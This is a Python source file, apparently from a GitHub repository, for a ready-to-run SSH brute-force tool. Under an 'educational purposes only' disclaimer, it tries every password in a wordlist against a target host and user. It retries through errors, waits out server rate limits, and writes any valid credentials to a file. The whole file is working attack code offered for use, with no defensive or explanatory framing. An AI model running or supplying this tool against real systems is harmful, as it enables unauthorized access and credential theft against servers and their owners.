#!/usr/bin/env python3
"""
SSH Bruteforce Tool - For Educational Purposes Only
Author: GhostGTR666 - Gagaltotal666
github.com/gagaltotal/Bruteforce-SSH
"""

import paramiko
import socket
import time
import sys
import os
from colorama import init, Fore, Style

# Initialize colorama
init(autoreset=True)

# Color Definitions
GREEN = Fore.GREEN
RED = Fore.RED
RESET = Fore.RESET
BLUE = Fore.BLUE
YELLOW = Fore.YELLOW
CYAN = Fore.CYAN
MAGENTA = Fore.MAGENTA
BOLD = Style.BRIGHT
DIM = Style.DIM

# ASCII Art Banner
BANNER = f"""
{CYAN}{BOLD}
██████╗ ███████╗    ███████╗███████╗██╗  ██╗
██╔══██╗██╔════╝    ██╔════╝██╔════╝██║  ██║
██████╔╝█████╗      ███████╗███████╗███████║
██╔══██╗██╔══╝      ╚════██║╚════██║██╔══██║
██████╔╝██║         ███████║███████║██║  ██║
╚═════╝ ╚═╝         ╚══════╝╚══════╝╚═╝  ╚═╝
{MAGENTA}BRUTEFORCE SSH TOOL VERSION 1.0{CYAN}

{RESET}
{YELLOW}{DIM}[!] For Educational & Authorized Testing Purposes Only{RESET}
{YELLOW}{DIM}[!] Author: GhostGTR666 - Gagaltotal666{RESET}
{YELLOW}{DIM}[!] github.com/gagaltotal/Bruteforce-SSH{RESET}
"""


def clear_line():
    """Clear the current line in terminal."""
    sys.stdout.write('\033[2K\033[1G')
    sys.stdout.flush()


def print_progress(current, total, password, status=""):
    """Print progress bar on single line."""
    percentage = (current / total) * 100
    bar_length = 30
    filled = int(bar_length * current / total)
    bar = '█' * filled + '░' * (bar_length - filled)
    
    clear_line()
    print(f"{BLUE}┃{RESET} [{bar}] {percentage:5.1f}% {DIM}│{RESET} {current}/{total} │ {password[:20]:<20} {status}", end='', flush=True)


def is_ssh_open(hostname, username, password, max_retries=3, retry_delay=2):
    """
    Check if SSH credentials are valid.
    
    Args:
        hostname (str): Target host IP or domain
        username (str): SSH username
        password (str): Password to try
        max_retries (int): Maximum retry attempts for transient errors
        retry_delay (int): Delay between retries in seconds
    
    Returns:
        tuple: (success: bool, message: str)
    """
    client = None
    
    for attempt in range(max_retries):
        try:
            client = paramiko.SSHClient()
            client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
            
            client.connect(
                hostname=hostname,
                username=username,
                password=password,
                timeout=5,
                look_for_keys=False,
                allow_agent=False,
                banner_timeout=10
            )
            
            client.close()
            return True, f"{GREEN}[+] SUCCESS!{RESET}"
            
        except socket.timeout:
            if client:
                client.close()
            return False, f"{RED}[!] TIMEOUT{RESET}"
            
        except socket.error as e:
            if client:
                client.close()
            if attempt < max_retries - 1:
                time.sleep(retry_delay)
                continue
            return False, f"{RED}[!] SOCKET ERROR{RESET}"
            
        except paramiko.AuthenticationException:
            if client:
                client.close()
            return False, f"{RED}[-] FAILED{RESET}"
            
        except paramiko.SSHException as e:
            if client:
                client.close()
            error_msg = str(e).lower()
            
            if "quota" in error_msg or "too many" in error_msg or "rate" in error_msg:
                if attempt < max_retries - 1:
                    time.sleep(60)
                    continue
                return False, f"{YELLOW}[!] RATE LIMITED{RESET}"
            return False, f"{YELLOW}[!] SSH ERROR{RESET}"
            
        except EOFError:
            if client:
                client.close()
            if attempt < max_retries - 1:
                time.sleep(retry_delay)
                continue
            return False, f"{YELLOW}[!] EOF ERROR{RESET}"
            
        except Exception as e:
            if client:
                client.close()
            return False, f"{RED}[!] ERROR{RESET}"
    
    if client:
        client.close()
    return False, f"{RED}[!] MAX RETRIES{RESET}"


def load_passwords(filepath):
    """
    Load passwords from file, filtering empty lines.
    
    Args:
        filepath (str): Path to password list file
    
    Returns:
        list: List of passwords
    
    Raises:
        SystemExit: If file operations fail
    """
    if not os.path.exists(filepath):
        print(f"{RED}[!] Error: Password list file not found: {filepath}{RESET}")
        sys.exit(1)
    
    if not os.path.isfile(filepath):
        print(f"{RED}[!] Error: Path is not a file: {filepath}{RESET}")
        sys.exit(1)
    
    if os.path.getsize(filepath) == 0:
        print(f"{RED}[!] Error: Password list file is empty: {filepath}{RESET}")
        sys.exit(1)
    
    try:
        with open(filepath, 'r', encoding='utf-8', errors='ignore') as f:
            passwords = [line.strip() for line in f if line.strip()]
    except PermissionError:
        print(f"{RED}[!] Error: Permission denied: {filepath}{RESET}")
        sys.exit(1)
    except Exception as e:
        print(f"{RED}[!] Error reading file: {e}{RESET}")
        sys.exit(1)
    
    return passwords


def save_credentials(username, host, password, filepath="credentials.txt"):
    """
    Save found credentials to file.
    
    Args:
        username (str): SSH username
        host (str): Target host
        password (str): Found password
        filepath (str): Output file path
    """
    try:
        with open(filepath, 'a', encoding='utf-8') as f:
            timestamp = time.strftime("%Y-%m-%d %H:%M:%S")
            f.write(f"[{timestamp}] {username}@{host}:{password}\n")
        print(f"\n{GREEN}[+] Credentials saved to: {filepath}{RESET}")
    except Exception as e:
        print(f"\n{RED}[!] Failed to save credentials: {e}{RESET}")


def validate_host(hostname):
    """
    Basic hostname/IP validation.
    
    Args:
        hostname (str): Hostname or IP to validate
    
    Returns:
        bool: True if valid format
    """
    if not hostname or len(hostname) > 253:
        return False
    
    try:
        socket.inet_aton(hostname)
        return True
    except socket.error:
        pass
    
    if all(c.isalnum() or c in '.-_' for c in hostname):
        return True
    
    return False


def main():
    """Main function to run SSH bruteforce."""
    print(BANNER)
    
    import argparse
    
    parser = argparse.ArgumentParser(
        description="SSH Bruteforce Tool - For Educational Purposes Only",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog=f"""
{CYAN}Examples:{RESET}
  python %(prog)s 192.168.1.100 -u root -P passlist.txt
  python %(prog)s example.com -u admin --passlist passwords.txt
  python %(prog)s 10.0.0.1 -u root -P wordlist.txt -d 0.5 -o results.txt
        """
    )
    
    parser.add_argument(
        "host",
        help="Hostname or IP Address of SSH Server"
    )
    parser.add_argument(
        "-P", "--passlist",
        required=True,
        help="Password list file (one password per line)"
    )
    parser.add_argument(
        "-u", "--user",
        required=True,
        help="SSH username"
    )
    parser.add_argument(
        "-o", "--output",
        default="credentials.txt",
        help="Output file for valid credentials (default: credentials.txt)"
    )
    parser.add_argument(
        "-d", "--delay",
        type=float,
        default=0,
        help="Delay between attempts in seconds (default: 0)"
    )
    parser.add_argument(
        "-t", "--timeout",
        type=int,
        default=5,
        help="Connection timeout in seconds (default: 5)"
    )
    parser.add_argument(
        "-v", "--verbose",
        action="store_true",
        help="Show verbose output"
    )
    
    args = parser.parse_args()
    
    if not validate_host(args.host):
        print(f"{RED}[!] Invalid hostname/IP: {args.host}{RESET}")
        sys.exit(1)
    
    print(f"\n{BOLD}{'═' * 55}{RESET}")
    print(f"{CYAN}{BOLD}  TARGET INFORMATION{RESET}")
    print(f"{'═' * 55}")
    print(f"  {DIM}Host:{RESET}         {args.host}")
    print(f"  {DIM}Username:{RESET}     {args.user}")
    print(f"  {DIM}Password List:{RESET} {args.passlist}")
    print(f"  {DIM}Output File:{RESET}   {args.output}")
    print(f"  {DIM}Delay:{RESET}         {args.delay}s")
    print(f"  {DIM}Timeout:{RESET}       {args.timeout}s")
    print(f"{'═' * 55}\n")
    
    passwords = load_passwords(args.passlist)
    total = len(passwords)
    
    print(f"{BLUE}[*] Loaded {GREEN}{total}{BLUE} passwords{RESET}")
    print(f"{BLUE}[*] Starting bruteforce on {GREEN}{args.host}{BLUE}...{RESET}")
    print(f"{BLUE}[*] Press {YELLOW}Ctrl+C{BLUE} to stop{RESET}\n")
    
    start_time = time.time()
    found = False
    attempts = 0
    
    try:
        for index, password in enumerate(passwords, 1):
            attempts += 1
            
            if not args.verbose:
                print_progress(index, total, password, "")
            else:
                print(f"{DIM}[{index}/{total}]{RESET} Trying: {password}")
            
            success, message = is_ssh_open(
                args.host, 
                args.user, 
                password,
                max_retries=3
            )
            
            if success:
                clear_line()
                print(f"\n{BOLD}{'═' * 55}{RESET}")
                print(f"{GREEN}{BOLD}  ✓ VALID CREDENTIALS FOUND!{RESET}")
                print(f"{'═' * 55}")
                print(f"  {CYAN}HOSTNAME:{RESET} {args.host}")
                print(f"  {CYAN}USERNAME:{RESET} {args.user}")
                print(f"  {CYAN}PASSWORD:{RESET} {GREEN}{password}{RESET}")
                print(f"{'═' * 55}{RESET}\n")
                
                save_credentials(args.user, args.host, password, args.output)
                found = True
                break
            
            if not args.verbose and "RATE" in message:
                print_progress(index, total, password, message)
                print()
            
            if args.delay > 0:
                time.sleep(args.delay)
    
    except KeyboardInterrupt:
        clear_line()
        print(f"\n\n{YELLOW}[!] Interrupted by user (Ctrl+C){RESET}")
    
    elapsed = time.time() - start_time
    avg_time = elapsed / attempts if attempts > 0 else 0
    
    print(f"\n{BOLD}{'═' * 55}{RESET}")
    print(f"{CYAN}{BOLD}  SUMMARY{RESET}")
    print(f"{'═' * 55}")
    
    if found:
        print(f"  {GREEN}Status:{RESET}         {GREEN}SUCCESS - Credentials Found!{RESET}")
    else:
        print(f"  {RED}Status:{RESET}         {RED}FAILED - No Valid Credentials{RESET}")
    
    print(f"  {DIM}Attempts:{RESET}       {attempts}/{total}")
    print(f"  {DIM}Time Elapsed:{RESET}   {elapsed:.2f} seconds")
    print(f"  {DIM}Avg per Attempt:{RESET} {avg_time:.4f} seconds")
    print(f"{'═' * 55}{RESET}\n")


if __name__ == "__main__":
    main()